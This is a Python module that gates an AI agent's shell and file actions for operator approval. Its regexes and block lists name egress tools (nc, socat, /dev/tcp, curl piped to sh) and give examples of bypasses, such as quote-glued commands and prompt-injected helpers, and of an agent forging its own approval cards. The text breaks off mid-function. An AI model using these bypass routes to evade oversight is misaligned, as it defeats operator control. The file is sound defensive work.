"""Gated actions: whatever the permission settings allow, these always stop for the operator.

C1 denies them with a reason the model sees; C3 turns the same check into an approval card.
Deliberately conservative (a false stop costs one approval; a missed one can merge or rewrite
history): a command is split on shell separators and each piece is checked."""
from __future__ import annotations

import re
from bisect import bisect_left
from pathlib import Path

HOME = Path.home()
CONDUCTOR_DIR = Path("/Users/Manoj/calwbot/logs/conductor")
GATED_DIRS = (HOME / ".claude", HOME / "Library" / "LaunchAgents", Path("/Users/Manoj/calwbot/trader"),
              CONDUCTOR_DIR)
# files the daemon reads to decide what it builds and spends (repos, credits): writes stop for the
# operator, reads stay open; other files under logs/navigator are not gated
NAVIGATOR_CONTROL_DIR = Path("/Users/Manoj/calwbot/logs/navigator")
_NAV_CONTROL_NAME = re.compile(r"^(repos\.json(\..*)?|credits\.json(\..*)?)$")
READ_TOOLS = {"Read": "file_path", "Grep": "path", "Glob": "path", "NotebookRead": "notebook_path"}
MEMORY_DIR = re.compile(r"^" + re.escape(str(HOME / ".claude" / "projects")) + r"/[^/]+/memory/")
GATED_NAMES = {"settings.json", "settings.local.json", "CLAUDE.md", ".claude.json", ".mcp.json"}
WRITE_TOOLS = {"Write": "file_path", "Edit": "file_path", "MultiEdit": "file_path",
               "NotebookEdit": "notebook_path"}
GIT_GATED = {"merge", "push", "pull", "rebase", "cherry-pick", "revert", "am", "filter-branch",
             "filter-repo", "update-ref", "replace"}
LAUNCHCTL_GATED = {"load", "unload", "bootstrap", "bootout", "remove", "enable", "disable",
                   "kickstart", "kill", "submit"}
CREDITS_CLI_WRITES = {"set-balance", "force", "reset-exhausted"}  # status/events/verify stay open
NAVIGATOR_GATED = {"merge", "reject", "audited", "approve", "decline", "abandon"}
# any of these in a Bash command means it may write a protected file (reads get stopped too:
# the Read tool is the way to read them)
_PROTECTED_TEXT = re.compile(
    r"CLAUDE\.md|settings(\.local)?\.json|\.claude\.json|\.mcp\.json|\.git/hooks|Library/LaunchAgents"
    r"|\.claude/(settings|hooks|agents|commands|skills|output-styles)")
# ~/.claude/plugins holds skill helper files the conversation reads a lot: a command that only
# READS there passes (2026-11-02); anything that could write, run code or hide a command stays gated
_PLUGINS_TEXT = re.compile(r"\.claude/plugins")
# Allowlist, not blocklist (cold audit 2026-11-02 found 12 ways past a blocklist): every word must
# be a plain literal or single-quoted (bash never expands either), every program a bare name from
# this list, and every option one we know only reads.
# no cd: the shell's cwd persists between Bash calls, so an allowed `cd ~/.claude/plugins/x` would
# aim the NEXT, plugin-free command (echo x > SKILL.md) there unseen (terminal review 1). Without
# cd, git also always runs in the conversation's own workspace repo with its own config.
_READ_PROGRAMS = {"ls", "cat", "head", "tail", "grep", "find", "wc", "stat", "sed", "cut", "echo",
                  "test", "pwd", "true", "git"}
_SEPARATORS = {";", "&&", "||", "|"}
_PLAIN = re.compile(r"^[A-Za-z0-9_./~:=,+%@-]+$")  # no $ { } * ? [ ] \ " ! ` ( ) < > & | ;
_STDERR_ONLY = re.compile(r"(?<=\s)2>(/dev/null|&1)(?=\s|$|;|\|)")
_VAR_USE = re.compile(r"^\$([A-Za-z_][A-Za-z0-9_]*)(/[A-Za-z0-9_./~:=,+%@-]*)?$")
_ASSIGN_LITERAL = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)=([A-Za-z0-9_./~:,+%@][A-Za-z0-9_./~:=,+%@-]*)$")
_FIND_OK = {"-name", "-iname", "-path", "-ipath", "-type", "-maxdepth", "-mindepth", "-size", "-mtime",
            "-mmin", "-newer", "-print", "-print0", "-o", "-a", "-not", "-and", "-or", "-L", "-H"}
_SED_SCRIPT = re.compile(r"^(\d+(,\d+)?|\$|\d+,\$)?p$")  # print lines: 1,40p  5p  $p  10,$p
_GIT_READ = {"status", "log", "show", "diff", "rev-parse"}
_GIT_ARG_BAD = re.compile(r"^--(output|ext-diff|textconv|git-dir|work-tree|exec|upload-pack|config)")


def _word(tok: str) -> str | None:
    """The literal value of a lexed word, or None when bash could expand or reinterpret it."""
    if len(tok) >= 2 and tok[0] == tok[-1] == "'":
        inner = tok[1:-1]
        return inner if "'" not in inner else None
    return tok if _PLAIN.match(tok) else None


def _args_read_only(prog: str, args: list[str]) -> bool:
    if prog == "git":
        if not args or args[0].startswith("-"):
            return False  # no -C / -c / --git-dir: only the workspace's own repo, its own config
        sub, rest = args[0], args[1:]
        if any(_GIT_ARG_BAD.match(a) for a in rest):
            return False
        if sub in _GIT_READ:
            return True
        if sub == "branch":
            return all(a in ("--show-current", "--list", "-a", "-r", "-v", "-vv") for a in rest)
        return sub == "worktree" and rest == ["list"]
    if prog == "find":
        return all(not a.startswith("-") or a in _FIND_OK for a in args)
    if prog == "sed":
        flags = [a for a in args if a.startswith("-")]
        plain = [a for a in args if not a.startswith("-")]
        return set(flags) <= {"-n", "-E"} and bool(plain) and bool(_SED_SCRIPT.match(plain[0]))
    return True  # ls cat head tail grep wc stat cut echo test cd pwd true: no write/exec options


def _plugins_read_only(command: str) -> bool:
    """True only if every piece of the command is a known read-only program with only literal
    words, no output redirection, substitution, subshell or path escape. Unsure = False."""
    import shlex
    if "\n" in command or "`" in command or "\\" in command or ".." in command:
        return False
    # stderr-only redirects, written exactly as ' 2>/dev/null' or ' 2>&1', are the only ones allowed
    command = _STDERR_ONLY.sub(" ", command)
    def lexed(posix: bool) -> list[str]:
        lex = shlex.shlex(command, posix=posix, punctuation_chars=True)
        lex.commenters = ""  # '#' is literal: a comment can't hide the rest of the command from us
        lex.wordchars += "~-./=,+%@:$*?[]{}!"  # keep these inside one word, then judge the whole word
        return list(lex)
    try:
        tokens, joined = lexed(False), lexed(True)
    except ValueError:
        return False
    # bash glues adjacent words into ONE argument ('1p'';w FILE' is the single sed script
    # "1p;w FILE"); posix=True does the same. If the two readings differ, bash would see words
    # we never checked (terminal review 1, 2026-11-02)
    unquoted = [t[1:-1] if len(t) >= 2 and t[0] == t[-1] == "'" else t for t in tokens]
    if unquoted != joined:
        return False
    pieces: list[list[str]] = [[]]
    known: dict[str, str] = {}  # NAME=literal set earlier in this command (S=/path; ls $S/x)
    for tok in tokens:
        if tok in _SEPARATORS:
            if len(pieces[-1]) == 1 and (a := _ASSIGN_LITERAL.match(pieces[-1][0])):
                known[a.group(1)] = a.group(2)  # usable by the pieces after this one
            pieces.append([])
            continue
        if m := _VAR_USE.match(tok):
            if m.group(1) not in known:
                return False  # $X we didn't see set to a plain literal: could be anything
            tok = known[m.group(1)] + (m.group(2) or "")
        word = _word(tok)
        if word is None:
            return False  # redirection, operator, expansion, double quotes, glob…
        pieces[-1].append(word)
    for words in pieces:
        if not words:
            continue
        if len(words) == 1 and (a := _ASSIGN_LITERAL.match(words[0])):
            known[a.group(1)] = a.group(2)  # a plain literal not starting with '-': expands to itself
            continue
        prog = words[0]
        if "/" in prog or "=" in prog or prog not in _READ_PROGRAMS:
            return False  # a path (./ls, /tmp/x/cat), VAR=x, or a program we don't know
        if not _args_read_only(prog, words[1:]):
            return False
    return True


# the conversation must never reach its own approval channels (approve its own card, read or
# forge cards.json, restart the conductor to reload a forged file)
_CONDUCTOR_TEXT = re.compile(r"navigator\.conductor|conductor\.sock|logs/conductor|com\.calwbot\.conductor"
                             r"|api/v1/chat|cards\.json|tools/chat\.sh")
# bare names too: `cd logs/navigator && cp x repos.json` must not slip past
_NAV_CONTROL_TEXT = re.compile(r"repos\.json|credits\.json|NAVIGATOR_REPOS_FILE|NAVIGATOR_CREDITS_STATE")
# the hot settings (mode dry_run/execute, merge toggles) are the ACT document navigator/settings at
# /api/v1/agent/docs/<key>: a write needs a card, a GET and a bare mention stay open
_SETTINGS_DOC_TEXT = re.compile(r"navigator(/|%2[Ff])settings")
_HTTP_WRITE = re.compile(r"-X\s*(PUT|POST|PATCH)\b|--request[\s=]+(PUT|POST|PATCH)\b"
                         r"|(^|\s)(-d|--data[\w-]*|--json|--upload-file|-T|-F|--form)(\s|=|'|\"|$)"
                         r"|\.(put|post|patch|request)\(|\bmethod\s*=\s*['\"](PUT|POST|PATCH)", re.I)
# writes to the GitHub API without gh (2026-11-11). Own regex, not _HTTP_WRITE: that one stops at
# PUT/POST/PATCH, and `curl -X DELETE https://api.github.com/repos/o/r` deletes a repository. Case
# matters for the short curl flags (-f is "fail", -F is "form"), not for the method words. Linear:
# single scans, no nested quantifiers; the host literal is tested first so it only runs on matches.
_GITHUB_API_HOST = ("api.github.com", "github.com/api")
_GITHUB_API_WRITE = re.compile(
    r"-X\s*(?i:PUT|POST|PATCH|DELETE)\b|--request[\s=]+(?i:PUT|POST|PATCH|DELETE)\b"
    r"|(?:^|\s)(?:-d|--data[\w-]*|--json|--upload-file|-T|-F|--form)(?:\s|=|'|\"|$)"
    r"|\.(?i:put|post|patch|delete|request)\(|\b(?i:method)\s*=\s*['\"](?i:PUT|POST|PATCH|DELETE)")
_TRADER = re.compile(r"(^|[\s/'\"=:])trader(/|\s|$)")
_SPLIT = re.compile(r"[\s;&|(){}<>`$]+")
_REVISION = re.compile(r"^(HEAD|@)([~^]\d*)+$|^[0-9a-f]{7,40}$")
APPROVAL_HINT = ("needs the operator's approval (approval cards arrive in C3; until then ask the "
                 "operator to run it from the terminal)")


_GH_WRITE_METHODS = {"POST", "PATCH", "PUT", "DELETE"}
_GH_BODY_FLAGS = {"-f", "-F", "--field", "--raw-field", "--input"}
_GH_REPOS_ENDPOINT = re.compile(r"^/?(repos/|user/repos|orgs/[^/]+/repos)")


def _gh_reason(tokens: list[str], i: int) -> str | None:
    """tokens[i] is gh. Specific rules (own reason text) so that relaxing the blanket "any gh" stop
    later cannot silently ungate a visibility change, a create or a delete."""
    j = i + 1
    while j < len(tokens) and tokens[j].startswith("-"):
        j += 2 if tokens[j] in ("-R", "--repo") else 1
    if j >= len(tokens):
        return None
    group, rest = tokens[j], tokens[j + 1:j + 40]
    sub = rest[0] if rest else ""
    if group == "repo":
        if sub == "edit" and any(t.startswith("--visibility") or t == "--accept-visibility-change-consequences"
                                 for t in rest):
            return "gh repo edit --visibility changes who can see a repository"
        if sub == "create":
            return "gh repo create makes a new repository (public unless told otherwise)"
        if sub == "delete":
            return "gh repo delete removes a repository"
    if group == "api":
        writes = False
        for k, t in enumerate(rest):
            if t in ("-X", "--method") and k + 1 < len(rest) and rest[k + 1].upper() in _GH_WRITE_METHODS:
                writes = True
            elif t.startswith("--method=") and t[9:].upper() in _GH_WRITE_METHODS:
                writes = True
            elif t.startswith("-X") and len(t) > 2 and t[2:].upper() in _GH_WRITE_METHODS:
                writes = True
            elif t in _GH_BODY_FLAGS or t.split("=", 1)[0] in _GH_BODY_FLAGS:
                writes = True  # a body flag turns the call into a POST
            elif len(t) > 2 and t[:2] in ("-f", "-F") and t[2] != "-":
                writes = True  # -fprivate=false
        if writes and any(_GH_REPOS_ENDPOINT.match(t) for t in rest):
            return "gh api writes to a repository (visibility, create, delete, transfer)"
    return None


_LOCAL_SOURCE = re.compile(r"^(/|\./|\.\./|~)")
_VALUE_OPTS = {"-b", "--branch", "--depth", "-o", "--origin", "--template", "-c", "--config", "--reference",
               "--reference-if-able", "-j", "--jobs", "--separate-git-dir", "--filter", "--shallow-since",
               "--shallow-exclude", "--server-option"}
_REMOTE_NET_SUBS = {"add", "set-url", "show", "update", "prune", "set-head"}
_SUBMODULE_NET_SUBS = {"update", "add", "init", "sync", "foreach", "set-url"}


def _is_local_source(tok: str) -> bool:
    if tok.startswith("file://"):
        return Path(tok[7:]).is_absolute() and (str(HOME) + "/") in (tok[7:] + "/")
    return bool(_LOCAL_SOURCE.match(tok)) and "://" not in tok


def _first_source(tokens: list[str], k: int, end: int) -> str | None:
    """The first non-option argument of a clone/fetch in tokens[k:end] (skipping the values of known
    value options)."""
    while k < end:
        t = tokens[k]
        if t.startswith("-"):
            k += 2 if t in _VALUE_OPTS else 1
            continue
        return t
    return None


_INSTEADOF = re.compile(r"(?i)^url\..*\.(push)?insteadof")


def _any_between(marks: list[int], lo: int, hi: int) -> bool:
    """True when a sorted list of token positions has one in [lo, hi)."""
    p = bisect_left(marks, lo)
    return p < len(marks) and marks[p] < hi


def _git_network_reason(sub: str, tokens: list[str], start: int, end: int,
                        packs: list[int], insteadofs: list[int]) -> str | None:
    """Git subcommands that reach the network or pull outside code. Reads tokens[start:end] only: the
    same shell piece. `packs`/`insteadofs` are the sorted positions of the tokens that match those
    rules, found once per command so a long command stays linear."""
    if _any_between(packs, start, end):
        return f"git {sub} with --upload-pack runs a program"
    if sub == "clone":
        src = _first_source(tokens, start, end)
        if src is None or not _is_local_source(src):
            return "git clone brings in code from outside"
    if sub == "fetch":
        src = _first_source(tokens, start, end)
        if src is None or not _is_local_source(src):
            return "git fetch reaches a remote (outside code)"
    if sub == "ls-remote":
        return "git ls-remote contacts a remote"
    first = tokens[start] if start < end else None
    if sub == "submodule" and first in _SUBMODULE_NET_SUBS:
        return f"git submodule {first} pulls code from outside"
    if sub == "remote" and first in _REMOTE_NET_SUBS:
        return f"git remote {first} adds, changes or contacts a remote"
    if sub == "config" and _any_between(insteadofs, start, end):
        return "git config url.*.insteadOf redirects where git fetches from"
    return None


_PIP_PREFIXES = {"pi", "py", "uv"}  # cheap pre-filter: pip*, pipx, python*, uv, uvx
_PIP_PROG = re.compile(r"^pip(\d+(\.\d+)*)?$")
_PY_PROG = re.compile(r"^python(\d+(\.\d+)*)?$")


def _pip_reason(tokens: list[str], i: int, end: int) -> str | None:
    """tokens[i] may be pip/pip3/python -m pip/uv/uvx/pipx. Every install brings code from outside:
    no venv exception (operator decision 2026-11-11), a card per install."""
    why = "installs code from outside"
    prog = tokens[i].rsplit("/", 1)[-1]
    rest = tokens[i + 1:min(i + 9, end)]
    if _PIP_PROG.match(prog):
        return why if "install" in rest[:6] else None
    if _PY_PROG.match(prog):
        for k in range(len(rest) - 1):
            if rest[k] == "-m" and rest[k + 1] == "pip":
                return why if "install" in rest[k + 2:k + 8] else None
        return None
    if prog == "uvx":
        return "uvx runs code downloaded from outside"
    if prog == "pipx":
        return why if rest and rest[0] in ("install", "inject") else None
    if prog == "uv":
        sub = next((t for t in rest if not t.startswith("-")), "")
        after = rest[rest.index(sub) + 1:] if sub else []
        if sub in ("add", "sync"):
            return why
        if sub == "pip":
            return why if after and after[0] in ("install", "sync") else None
        if sub == "tool":
            return why if after and after[0] in ("install", "run", "upgrade") else None
        if sub == "run":
            return why if any(t == "--with" or t.startswith("--with-") or t.startswith("--with=") for t in after) else None
    return None


def _git_reason(tokens: list[str], i: int, end: int, packs: list[int], insteadofs: list[int]) -> str | None:
    """tokens[i] is a git program; look at its subcommand. `end` is where its shell piece stops: the
    network rules read only that far, so a later piece cannot supply the local path that clears them."""
    i += 1
    while i < len(tokens) and tokens[i].startswith("-"):
        i += 2 if tokens[i] in ("-C", "-c") else 1
    if i >= len(tokens):
        return None
    sub, rest = tokens[i], tokens[i + 1:i + 8]
    if sub in GIT_GATED:
        return f"git {sub} changes branches or history"
    if sub == "reset" and ({"--hard", "--keep", "--merge"} & set(rest) or any(_REVISION.match(t) for t in rest)):
        return "git reset moves a branch"
    if sub == "commit" and "--amend" in rest:
        return "git commit --amend rewrites history"
    if sub == "branch" and {"-f", "--force", "-D", "-d", "--delete", "-M", "-m"} & set(rest):
        return "git branch moves, renames or deletes a branch"
    if sub in ("checkout", "switch") and {"-B", "-C", "--force-create"} & set(rest):
        return f"git {sub} resets a branch"
    return _git_network_reason(sub, tokens, i + 1, end, packs, insteadofs)


def _bash_reason(command: str) -> str | None:
    # one scan over the whole command, quotes removed: wrappers (nohup, xargs, subshells, if/then,
    # bash -lc '...', echo ... | sh) can't hide a gated word anywhere in it. Conservative on
    # purpose - a false stop costs one approval.
    if _TRADER.search(command):
        return "touches trader/ (money paths)"
    if m := _CONDUCTOR_TEXT.search(command):
        return f"touches the chat service's own approvals ({m.group(0)})"
    if m := _NAV_CONTROL_TEXT.search(command):
        return f"touches {m.group(0)} (which repos Navigator builds, its credits state)"
    if (m := _SETTINGS_DOC_TEXT.search(command)) and _HTTP_WRITE.search(command):
        return f"writes the Navigator settings document ({m.group(0)}: mode, merge toggles)"
    if any(h in command for h in _GITHUB_API_HOST) and _GITHUB_API_WRITE.search(command):
        return "writes to the GitHub API without gh (repository visibility, create, delete)"
    if m := _PROTECTED_TEXT.search(command):
        return f"touches {m.group(0)} (permissions, hooks or services)"
    if (m := _PLUGINS_TEXT.search(command)) and not _plugins_read_only(command):
        return f"touches {m.group(0)} (permissions, hooks or services)"
    cleaned = command.replace('"', " ").replace("'", " ")
    tokens = [t for t in _SPLIT.split(cleaned) if t]
    # where each token's shell piece ends (same separators as _SPLIT, so the flat list is identical)
    ends: list[int] = []
    for piece in re.split(r"[;&|\n`(){}<>]+", cleaned):
        n = len([t for t in re.split(r"[\s$]+", piece) if t])
        ends += [len(ends) + n] * n
    packs = [k for k, t in enumerate(tokens) if t.startswith(("--upload-pack", "--receive-pack"))]
    insteadofs = [k for k, t in enumerate(tokens) if _INSTEADOF.match(t)]
    for i, tok in enumerate(tokens):
        prog = tok.rsplit("/", 1)[-1]
        nxt = tokens[i + 1] if i + 1 < len(tokens) else ""
        if prog == "git" and (r := _git_reason(tokens, i, ends[i], packs, insteadofs)):
            return r
        if prog == "gh" and (r := _gh_reason(tokens, i)):
            return r
        if prog[:2] in _PIP_PREFIXES and (r := _pip_reason(tokens, i, ends[i])):
            return r
        if prog == "launchctl" and nxt in LAUNCHCTL_GATED:
            return f"launchctl {nxt} installs or removes a service"
        if prog == "claude":
            return "starts another Claude, which runs outside this conversation's approval gate"
        if prog == "gh":
            return "gh talks to GitHub (git stays local)"
        if prog == "navigator.credits" and i and tokens[i - 1] == "-m":
            for sub in tokens[i + 1:min(i + 4, ends[i])]:  # a few tokens: options may come first
                if sub in CREDITS_CLI_WRITES:
                    return f"navigator.credits {sub} writes the credits state"
        if prog == "navigator" and nxt in NAVIGATOR_GATED:
            return f"navigator {nxt} decides a run"
        if prog == "navigator" and nxt == "settings" and tokens[i + 2:i + 3] in (["set"], ["unset"]):
            return f"navigator settings {tokens[i + 2]} writes the Navigator settings document"
    return _egress_reason(command, tokens, ends, cleaned)


# ---- gate gaps A (2026-11-11): disguised commands and egress ----
# A prompt-injected conductor can tell a helper to download code and run it, decode or pipe hidden
# text into a shell, run inline interpreter code that reaches the network, or send data off this
# machine; with delegate on the allow list the gate is the floor. The four rules live in
# _egress_reason, which _bash_reason reaches ONLY after every rule above returned None: no existing
# outcome or reason can be weakened, reordered or pre-empted. They scan the whole command like the
# rules above (wrappers, subshells, bash -lc '…' can't hide a word) and stay linear: fixed re.search
# calls with plain alternations (no X[^…]*Y from a repeatable literal), one extra token pass with
# O(1) work per token, and an opener pass (| <( $( ` $VAR and redirects) whose look-backs are bounded.
_SHELLS = {"sh", "bash", "zsh", "dash", "ksh", "fish"}
_INTERPS = {"node", "perl", "ruby", "php"}  # python via _PY_PROG
_STDIN_READERS = _SHELLS | _INTERPS | {"source", "."}  # … /dev/stdin as their script
_SCRIPT_PROGS = _SHELLS | _INTERPS | {"eval", "source", "."}  # may take a script from $( ` <( $VAR <<<
_WRAPPERS = {"sudo", "env", "command", "exec", "nohup", "time", "nice", "timeout", "xargs", "caffeinate",
             "stdbuf"}
_ASSIGN = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
_NUMBER = re.compile(r"^[0-9]+(\.[0-9]+)?[smhd]?$")  # timeout 5, timeout 1.5m, nice -n 10
_C_FLAG = re.compile(r"^-[A-Za-z]*c")  # -c -lc -ec: the script is the next argument
# pure network or data-copy programs that never appear in this repo's dev/test/build commands
# (0 corpus hits): any token stops, like the rules above (timeout 5 nc would pass a piece-first check)
_EGRESS_PROGS = {"nc", "ncat", "netcat", "socat", "telnet", "ftp", "sftp", "scp", "ssh", "mail", "sendmail",
                 "gsutil", "rclone"}
_HTTPIE = {"http", "https", "httpie", "xh"}
_WRITE_METHODS = {"POST", "PUT", "PATCH", "DELETE"}
# curl's short flags are case-sensitive: a cluster holding d, T or F writes (-d -d@f -sd -T -Tf -F
# -Fx=@f; -f is "fail", so not _HTTP_WRITE, which ignores case), one holding o or O saves a download
# (-o -O -fsSLo; -o /dev/null does not); base64/openssl decode with d or D, xxd reverts with r
_SHORT_FLAG = re.compile(r"^-([A-Za-z]+)")
_CURL_OUT_LONG = ("--output", "--remote-name")
_WGET_WRITE = ("--post-data", "--post-file", "--body-data", "--body-file", "--method")
_OPENSSL_B64 = {"base64", "enc", "-base64", "-a", "-A"}
_RSYNC_REMOTE = re.compile(r"^(rsync://|[^/:\s-][^/:]*:)")  # host:path user@host:/p, not a path or flag
_CURL_WGET = re.compile(r"(?i)\b(curl|wget)\b")
_DEV_NET = re.compile(r"/dev/(tcp|udp)/")
_LOCAL_HOSTS = {"localhost", "127.0.0.1", "::1", "[::1]", "0.0.0.0"}
# curated, call-shaped markers (requests. not requests; urlopen( not open) matched on the raw command,
# since quotes carry meaning in require('http'). HTTP clients are exempt when every literal host
# is this machine; the others (raw sockets, mail, ftp, ssh, AppleScript shell) never are.
_NET_HTTP = re.compile(r"urllib|http\.client|requests\.|httpx|aiohttp|urlopen\(|fetch\(|require\(['\"]https?['\"]"
                       r"|LWP|open-uri|NSURL")
_NET_OTHER = re.compile(r"socket\.socket|socket\.create_connection|smtplib|ftplib|websocket|paramiko"
                        r"|require\(['\"](net|dgram)['\"]|IO::Socket|Net::|do shell script")
_NODE_INLINE = {"-e", "--eval", "-p", "--print"}
_PERL_INLINE = re.compile(r"^-[A-Za-z]*[eE]$")
_XBIT = re.compile(r"^([ugoa]*[+=][rwstugo]*x|[0-7]*[1357][0-7]*)$")  # chmod +x, u+rx, 755
# a quote or backslash run glued between two word characters (g''it, gi\t, c''url) is the one way
# bash sees a word the quote-stripped token scan did not: those runs are removed and the glued text
# is judged by every rule too. Other quotes stay (T='a $b' keeps its literal, single-quoted value),
# and ='…' is a value, not glue.
_GLUED = re.compile(r"(?<=[^\s'\"\;&|(){}<>`$=])['\"\\]+(?=[^\s'\"\;&|(){}<>`$])")
_WORD = re.compile(r"[^\s;&|(){}<>`$]+")  # the same words as _SPLIT, with their offsets
_OPENER = re.compile(r"\|\|?|<\(|>\(|\$\(|\$\{?|`|<<<?|>>?|&>")
# T='pytest -q'; eval $T tests: a script that begins with a variable set to a literal earlier in the
# same command was scanned as literal text already. A value holding $ ` or \ stays non-literal.
_ASSIGNMENT = re.compile(r"(?:^|[\s;&|(])([A-Za-z_][A-Za-z0-9_]*)=")
_LITERAL_VALUE = re.compile(r"('[^'\n]*'|\"[^\"$`\\\n]*\"|[A-Za-z0-9_./~:=,+%@-]*)(?=[\s;&|)]|$)")
_NAME = re.compile(r"[A-Za-z_][A-Za-z0-9_]*")
# every program word the token pass acts on (python by prefix): a command holding none of them
# cannot trip a rule below, so the common case skips both passes after one set scan
_PROGS = frozenset(_SCRIPT_PROGS | _EGRESS_PROGS | _HTTPIE | {"curl", "wget", "base64", "xxd", "openssl", "uudecode",
                                                               "aws", "az", "rsync", "chmod", "osascript", "deno", "bun",
                                                               "stdin"})
_PY_NAMES = {"python", "python3", "python2"}


def _local_host(url: str) -> bool:
    """True when a token holding :// names this machine. An empty host is local only for file://
    (http://$HOST/x has no literal host: unknown, so not local)."""
    scheme, rest = url.split("://", 1)
    for c in "/?#":
        rest = rest.split(c, 1)[0]
    rest = rest.rsplit("@", 1)[-1]
    host = (rest.split("]", 1)[0] + "]" if rest.startswith("[") else rest.split(":", 1)[0]).lower()
    if not host:
        return scheme.lower().endswith("file")
    return host in _LOCAL_HOSTS or host.startswith("127.")


def _is_wrapper(t: str) -> bool:
    return t[0] == "-" or t.lower() in _WRAPPERS or _ASSIGN.match(t) is not None or _NUMBER.match(t) is not None


def _program_after(tokens: list[str], w: int) -> int | None:
    """The program a pipe or substitution feeds or runs: tokens[w:] past sudo/env/command/exec/
    nohup/time/nice/timeout/xargs, their flags, VAR=val and timeout's seconds (bounded)."""
    for j in range(w, min(len(tokens), w + 12)):
        if not _is_wrapper(tokens[j]):
            return j
    return None


def _prog_before(tokens: list[str], ends: list[int], w: int) -> tuple[int | None, bool]:
    """The program whose argument tokens[w] (or the opener before it) is: back over its flags within
    the piece, bounded. Also whether one of those flags is a -c cluster."""
    j, cflag = w - 1, False
    while j >= 0 and ends[j] == ends[w - 1] and w - j <= 16 and tokens[j][0] == "-":
        cflag = cflag or _C_FLAG.match(tokens[j]) is not None
        j -= 1
    if j < 0 or ends[j] != ends[w - 1] or w - j > 16:
        return None, False
    return j, cflag


def _leads_piece(tokens: list[str], ends: list[int], k: int) -> bool:
    """tokens[k] is its piece's program: only wrappers, flags, VAR=val or a number before it."""
    j = k - 1
    while j >= 0 and ends[j] == ends[k] and k - j <= 10:
        if not _is_wrapper(tokens[j]):
            return False
        j -= 1
    return j < 0 or ends[j] != ends[k]


def _inline_flag(tokens: list[str], k: int, end: int, ok) -> bool:
    """tokens[k] is an interpreter: do its flags (within the piece, bounded, before any script word)
    hold one that takes inline code? python -W ignore -c, node --eval, perl -ne."""
    j = k + 1
    while j < min(end, k + 10):
        t = tokens[j]
        if t[0] != "-":
            return False
        if ok(t):
            return True
        j += 2 if t in ("-W", "-X") else 1  # python flags that take a value
    return False


def _base(tok: str) -> str:
    return tok.rsplit("/", 1)[-1] if "/" in tok else tok


def _script_prog(word: str) -> bool:
    """Could this word (the one before an opener) be the program whose script the opener supplies?
    Shells, eval, source, ., the interpreters, python, or a flag of one (the look-back decides)."""
    if word[:1] == "-":
        return True
    q = word if word in _SCRIPT_PROGS else _base(word).lower()
    return q in _SCRIPT_PROGS or (q[:1] == "p" and _PY_PROG.match(q) is not None)


def _is_py(t: str) -> bool:
    return t == "-c"


def _is_node(t: str) -> bool:
    return t in _NODE_INLINE


def _is_perl(t: str) -> bool:
    return _PERL_INLINE.match(t) is not None


def _is_e(t: str) -> bool:
    return t == "-e"


def _is_r(t: str) -> bool:
    return t == "-r"


def _egress_reason(command: str, tokens: list[str], ends: list[int], cleaned: str) -> str | None:
    """Gate gaps A. Reached only when every existing rule returned None (so nothing above can be
    weakened or reordered); returns the first of G1 download-and-run, G2 decode/pipe-into-shell,
    G3 inline network code, G4 egress. `tokens`/`ends`/`cleaned` are the caller's (quotes removed)."""
    # g''it push, gi\t push, c''url … | sh: bash glues the pieces into one word the token scan saw
    # split. Judge the glued text by every rule too (it has no glued runs left, so this ends there).
    # This intentionally extends the existing text rules to backslash-escaped gated names: grep
    # "cards\.json" now stops like grep cards.json does (the two glued stops in the 2026-11-11 replay).
    if _GLUED.search(command) and (r := _bash_reason(_GLUED.sub("", command))):
        return r
    n = len(tokens)
    # nothing below fires without one of _PROGS (or a path, a python version, a capital letter that
    # lowercases to one, /dev/tcp): the common case ends here after one C-level set scan
    if ("/" not in cleaned and "python" not in cleaned and cleaned.islower() and _PROGS.isdisjoint(tokens)
            and not _DEV_NET.search(command)):
        return None
    # --- one token pass. Flags are recorded by position (sorted as built) so a program's own piece
    # can be searched with _any_between after the pass: O(log n) each, no per-token slicing. A token
    # that is neither a flag, a URL nor a program word of interest costs one set lookup.
    curls: list[int] = []
    wgets: list[int] = []
    b64s: list[int] = []
    xxds: list[int] = []
    openssls: list[int] = []
    writes: list[int] = []
    outs: list[int] = []
    posts: list[int] = []
    dflags: list[int] = []
    rflags: list[int] = []
    fetch_pieces: set[int] = set()  # ends[] of pieces holding curl/wget (a redirect or substitution after them)
    py_pieces: set[int] = set()  # ends[] of pieces holding python (for a heredoc after them)
    wget = decode = egress = inline = fed_shell = run = has_url = nonlocal_host = False
    for k, tok in enumerate(tokens):
        if tok[0] == "-":
            if tok[1:2] == "-":
                if tok.startswith(_CURL_OUT_LONG) and tokens[k + 1:k + 2] not in (["/dev/null"], ["-"]):
                    outs.append(k)
                elif tok.startswith(_WGET_WRITE):
                    posts.append(k)
                elif tok.startswith("--decode"):
                    dflags.append(k)
            elif (g := tok[1:]).isalpha() or (f := _SHORT_FLAG.match(tok)) and (g := f.group(1)):
                if "d" in g or "T" in g or "F" in g:
                    writes.append(k)
                if ("o" in g or "O" in g) and "/dev/null" not in tok and tokens[k + 1:k + 2] not in (["/dev/null"], ["-"]):
                    outs.append(k)
                if "d" in g or "D" in g:
                    dflags.append(k)
                if "r" in g:
                    rflags.append(k)
            continue
        if "://" in tok:
            has_url = True
            if not _local_host(tok):
                nonlocal_host = True
        pb = tok.rsplit("/", 1)[-1] if "/" in tok else tok
        if k == 0 or ends[k - 1] == k:
            pb = pb.lower()  # the first word of a piece: macOS runs CURL and SH too
        if pb in _PROGS:
            if pb == "curl":
                curls.append(k)
                fetch_pieces.add(ends[k])
            elif pb == "wget":
                wget = True
                wgets.append(k)
                fetch_pieces.add(ends[k])
            elif pb == "base64":
                b64s.append(k)
            elif pb == "xxd":
                xxds.append(k)
            elif pb == "openssl":
                openssls.append(k)
            elif pb == "uudecode":
                decode = True
            elif pb in _EGRESS_PROGS:
                egress = True
            elif pb == "aws" and tokens[k + 1:k + 2] in (["s3"], ["s3api"]):
                egress = True
            elif pb == "az" and tokens[k + 1:k + 2] == ["storage"]:
                egress = True
            elif pb in _HTTPIE and any(t in _WRITE_METHODS for t in tokens[k + 1:k + 4]):
                egress = True
            elif pb == "rsync" and any(t[0] != "-" and _RSYNC_REMOTE.match(t) for t in tokens[k + 1:min(ends[k], k + 40)]):
                egress = True
            elif pb == "chmod" and any(_XBIT.match(t) for t in tokens[k + 1:min(ends[k], k + 10)]):
                run = True
            elif pb in _SHELLS or pb == "source" or pb == ".":
                # sh x.sh / source x / . x with a script word (a -c script is literal and already scanned)
                if _leads_piece(tokens, ends, k):
                    j, cflag = k + 1, False
                    while j < min(ends[k], k + 10) and tokens[j][0] == "-":
                        cflag = cflag or _C_FLAG.match(tokens[j]) is not None
